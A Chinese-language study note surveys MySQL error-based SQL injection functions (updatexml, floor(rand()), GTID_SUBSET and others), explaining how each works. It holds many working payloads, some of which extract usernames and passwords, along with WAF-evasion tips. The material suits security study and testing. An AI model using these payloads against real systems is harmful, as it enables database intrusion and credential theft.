---
title: MySQL报错注入冷门“载体函数”综述——floor(rand())、GTID_SUBSET()、GTID_SUBTRACT()
published: 2026-12-25T10:00:00+08:00
description: MySQL 报错注入冷门“载体函数”综述
tags:
  - 笔记
category: 笔记（网安）
draft: false
pinned: false
lang: zh-CN
author: Ynm
comment: true
---
报错注入的核心思路只有一句话：**故意让数据库抛出一条包含我们想要的数据的错误信息，再从前端回显里把它读出来。**

下面这五个都是“让错误信息携带数据”的载体，但它们的**触发原理、版本要求、单次可回显长度、适用场景**差别很大。

| 载体                | 所属家族     | 最低版本     | 单次回显长度         | 关键依赖                  |
| ----------------- | -------- | -------- | -------------- | --------------------- |
| `updatexml()`     | XML 函数族  | 5.1.5    | **约 32 字节**​   | XML 函数可用              |
| `extractvalue()`  | XML 函数族  | 5.1.5    | **约 32 字节**​   | XML 函数可用              |
| `floor(rand())`   | 主键冲突族    | 5.0      | **约 64 字节**​   | 聚合函数 + GROUP BY + 多行表 |
| `GTID_SUBSET()`   | GTID 函数族 | **5.6**​ | **远大于 32 字节**​ | GTID 功能存在             |
| `GTID_SUBTRACT()` | GTID 函数族 | **5.6**​ | **远大于 32 字节**​ | GTID 功能存在             |

## 一、XML 函数族：`updatexml` / `extractvalue`

### 1. 语法

```text wrap
UpdateXML(xml_target, xpath_expr, new_xml)   -- 三段参数
ExtractValue(xml_frag, xpath_expr)           -- 两段参数
```

两者都会对第二个参数做 **XPath 语法解析**。一旦解析失败，MySQL 就把这个非法表达式原样塞进错误信息：

```text wrap
ERROR 1105 (HY000): XPATH syntax error: '~test~'
```

### 2. 典型载荷

```text wrap
-- updatexml
1 AND UPDATEXML(1, CONCAT(0x7e,(SELECT database()),0x7e), 1)

-- extractvalue
1 AND EXTRACTVALUE(1, CONCAT(0x7e,(SELECT database()),0x7e))
```

`0x7e` 就是 `~`，它既不是合法 XPath 字符（必然报错），又便于在回显里定位数据边界。

### 3. 致命短板：32 字节截断

错误信息里的 XPath 表达式**只保留前 32 个字符**，所以每次最多只能带出约 28~30 字节有效数据。读长内容必须分段：

```text wrap
AND UPDATEXML(1, CONCAT(0x7e,SUBSTR((SELECT password FROM users LIMIT 0,1),1,30),0x7e), 1)
AND UPDATEXML(1, CONCAT(0x7e,SUBSTR((SELECT password FROM users LIMIT 0,1),31,30),0x7e), 1)
```

### 4. 现状提醒

`updatexml` / `extractvalue` 自 **MySQL 8.0.17 起被标记为废弃**，更高版本（如 8.4）存在被移除的可能。实战中应先探测函数是否还存在：

```text wrap
AND UPDATEXML(1,'~',1)     -- 报 1105 说明可用
```

这两个函数因为太出名，**几乎所有 WAF 都有对应规则，单独使用成功率很低**，通常只作为“探路”手段。


## 二、主键冲突族：`floor(rand())`

### 1. 原理（这是最“玄学”的一个）

MySQL 执行 `GROUP BY` 时，会建一张**带唯一索引的临时表**来去重。流程是：

1. 取一行，计算分组表达式 → **查临时表里有没有这个键**
2. 没有 → **再算一次表达式**​ → 插入临时表

问题在于：如果表达式里含 `rand()`，**第 1 步和第 2 步算出来的值可能不一样**。当第 2 次算出的值恰好是临时表里已存在的键时，就撞上唯一索引：

```text wrap
ERROR 1062 (23000): Duplicate entry 'test1' for key 'group_key'
```

而那个“重复的键值”，正是我们用 `concat()` 拼进去的数据库数据。

### 2. 为什么必须是 `rand(0)*2` + `floor` + 聚合函数

| 要素               | 原因                                       |
| ---------------- | ---------------------------------------- |
| `rand(0)` 固定种子   | 让随机序列**可复现**，否则每次结果不同，无法稳定触发             |
| `*2` 再 `floor`   | 把 [0,1) 放大到 [0,2)，取整后得到 0/1 两个离散值，制造碰撞概率 |
| `count(*)` 等聚合函数 | 只有走聚合 + GROUP BY 路径，才会建带唯一索引的临时表         |
| 表行数 ≥ 3          | 行太少，随机序列跑不出碰撞，报错不出现                      |

### 3. 典型载荷

```text wrap
1 AND (SELECT 1 FROM (
    SELECT COUNT(*), CONCAT((SELECT database()), FLOOR(RAND(0)*2)) x
    FROM information_schema.tables GROUP BY x
) a)
```

`information_schema.tables` 永远有足够多的行，是最常用的“凑数表”。

### 4. 优缺点

- ✅ **突破 32 字节限制**，单次可带出约 64 字节（受唯一键长度限制）
- ✅ 不依赖 XML 功能，兼容极老版本（5.0 即可）
- ❌ 必须凑齐“聚合 + GROUP BY + 多行表”三件套，**不能用在简单的标量位置**
- ❌ 结果依赖优化器实现，某些版本/参数下可能不报错，需实测
- ❌ `rand`、`floor`、`group by` 全是 WAF 高频关键词

---

## 三、GTID 函数族：`GTID_SUBSET` / `GTID_SUBTRACT`（重点）

### 1. 背景：GTID 是什么

**GTID(Global Transaction Identifier)** 是 MySQL 5.6 引入的主从复制标识机制，每个事务有一个全局唯一编号，格式为：

```text wrap
server_uuid : 事务区间 [: 事务区间 ...]

3E11FA47-71CA-11E1-9E33-C80AA9429562:1-5:11-20
```

注意：**UUID 必须是 32 位十六进制加连字符，区间必须是数字**。这个“严格格式要求”，正是报错注入的入口。

### 2. 两个函数的语义

```text wrap
GTID_SUBSET(set1, set2)      -- 判断 set1 是否为 set2 的子集，返回 1/0/NULL
GTID_SUBTRACT(set1, set2)    -- 返回 set1 减去 set2 后的差集
```

正常用途是运维排查复制差异。但它们**会对两个参数做严格的 GTID 格式解析**，解析失败立刻抛错：

```text wrap
ERROR 1779 (HY000): Malformed GTID set specification '~test~~5.7.44~'.
```

**关键点：错误信息把非法字符串完整回显了，没有 32 字节截断。**

### 3. 载荷逐段拆解

```text wrap
1 AND GTID_SUBSET(CONCAT(0x7e, database(), 0x7e, 0x7e, version(), 0x7e), 1)
```

| 片段                                                      | 作用                                                  |
| ------------------------------------------------------- | --------------------------------------------------- |
| `1 AND`                                                 | 闭合原查询上下文，把恶意逻辑接进 WHERE                              |
| `GTID_SUBSET(`                                          | 载体函数，负责触发 1779 报错                                   |
| `CONCAT(0x7e, database(), 0x7e, 0x7e, version(), 0x7e)` | 拼出 `~库名~~版本号~`，双 `~` 分隔两个字段，便于肉眼切分                  |
| `, 1)`                                                  | 第二参数随便给个非法值即可——**MySQL 从左到右解析，arg1 先报错**，我们的数据就先弹出来 |

回显效果：

```text wrap
ERROR 1779 (HY000): Malformed GTID set specification '~test~~5.7.44~'.
```

### 4. 为什么它比前两个更“好用”

#### ① 突破 32 字节天花板

`updatexml` 只能吐 30 来个字符，而 1779 报错里的非法串是**完整回显**的，实际可带出 60~100+ 字节。这意味着**读一个 32 位 MD5 密码哈希只需一次请求**，而不是两次。

```text wrap
AND GTID_SUBSET(CONCAT(0x7e,(SELECT password FROM users LIMIT 0,1),0x7e),1)
```

#### ② 函数极度冷门，天然绕过 WAF

主流 WAF 的特征库围绕 `updatexml`、`extractvalue`、`floor`、`rand`、`group by` 建立，**GTID 系列长期不在名单里**。这是它最大的实战价值。

#### ③ 不需要 GROUP BY、不需要聚合、不需要多行表

它是纯标量函数，可以直接塞进任何表达式位置：

```text wrap
-- WHERE 里
?id=1 AND GTID_SUBSET(CONCAT(0x7e,database(),0x7e),1)

-- ORDER BY 里
?sort=(GTID_SUBSET(CONCAT(0x7e,database(),0x7e),1))

-- HAVING 里
?id=1 HAVING GTID_SUBSET(CONCAT(0x7e,database(),0x7e),1)

-- 子查询里
?id=(SELECT GTID_SUBSET(CONCAT(0x7e,database(),0x7e),1))
```

这种“位置自由度”是 `floor(rand())` 完全做不到的。

#### ④ 双函数互为备份

`GTID_SUBSET` 和 `GTID_SUBTRACT` **报错码、报错文案完全一致（都是 1779）**，但函数名不同。当某个 WAF 只拉黑了其中一个时，换另一个即可。同理还可以尝试：

- `WAIT_FOR_EXECUTED_GTID_SET(gtid_set, timeout)` —— 同样会校验 GTID 格式
- 大小写变形：`Gtid_Subset`、`GTID_subtract`
- 版本注释包裹：`/*!50600GTID_SUBSET*/(...)`

### 5. 限制与前置条件

|限制|说明|
|---|---|
|**版本 ≥ 5.6**​|GTID 功能引入版本；MariaDB 也支持|
|**函数必须存在**​|部分云数据库、精简编译版本、开启 `--skip-gtid` 类限制的环境可能不可用|
|**必须先探测**​|`AND GTID_SUBSET('a','b')` —— 返回 1779 才说明可用|
|**必须能看到报错**​|生产环境关闭详细报错（自定义 500 页、`display_errors=Off`）则整套失效|
|**报错即中断**​|语句直接失败，无法与其他取数逻辑串联|

### 6. 探测与利用的标准节奏

```text wrap
-- 第 1 步：确认函数存在且报错可见
1 AND GTID_SUBSET('a','b')
-- 期望：ERROR 1779 (HY000): Malformed GTID set specification 'a'.

-- 第 2 步：带出库名+版本
1 AND GTID_SUBSET(CONCAT(0x7e,database(),0x7e,0x7e,version(),0x7e),1)

-- 第 3 步：一次性拖出敏感字段（利用无截断优势）
1 AND GTID_SUBSET(CONCAT(0x7e,
    (SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1)
,0x7e),1)
```

---

## 四、横向选型建议

| 场景                     | 首选                                         |
| ---------------------- | ------------------------------------------ |
| 目标版本未知，先探路             | `updatexml` / `extractvalue`（最常见，成功率看 WAF） |
| 目标是老版本 MySQL 5.0/5.1   | `floor(rand())`                            |
| 目标 ≥ 5.6，且 WAF 较严      | **`GTID_SUBSET` / `GTID_SUBTRACT`**​       |
| 需要一次读长字符串              | **GTID 族**（无 32 字节截断）                      |
| 注入点在 ORDER BY / HAVING | **GTID 族**（标量函数，位置自由）                      |
| XML 函数被封、GTID 也被封      | 换扩展家族（见下）                                  |

### 扩展家族（备用弹药）

- **数值溢出**：`AND EXP(~(SELECT * FROM(SELECT version())a))` → `ERROR 1690: DOUBLE value is out of range`
- **几何类型**：`AND MULTIPOINT((SELECT * FROM(SELECT version())a))` → `ERROR 1367: Illegal non geometric ... value`
- **JSON 路径**：`AND JSON_EXTRACT(1, CONCAT('$[', (SELECT version()), ']'))`
- **重复列名**：`AND NAME_CONST((SELECT version()),1)`
- **类型转换**：`AND CAST((SELECT version()) AS SIGNED)`

这些的共同点是：**报错文案里会带上被转换/被解析的原始值**，原理与 GTID 族完全同源。
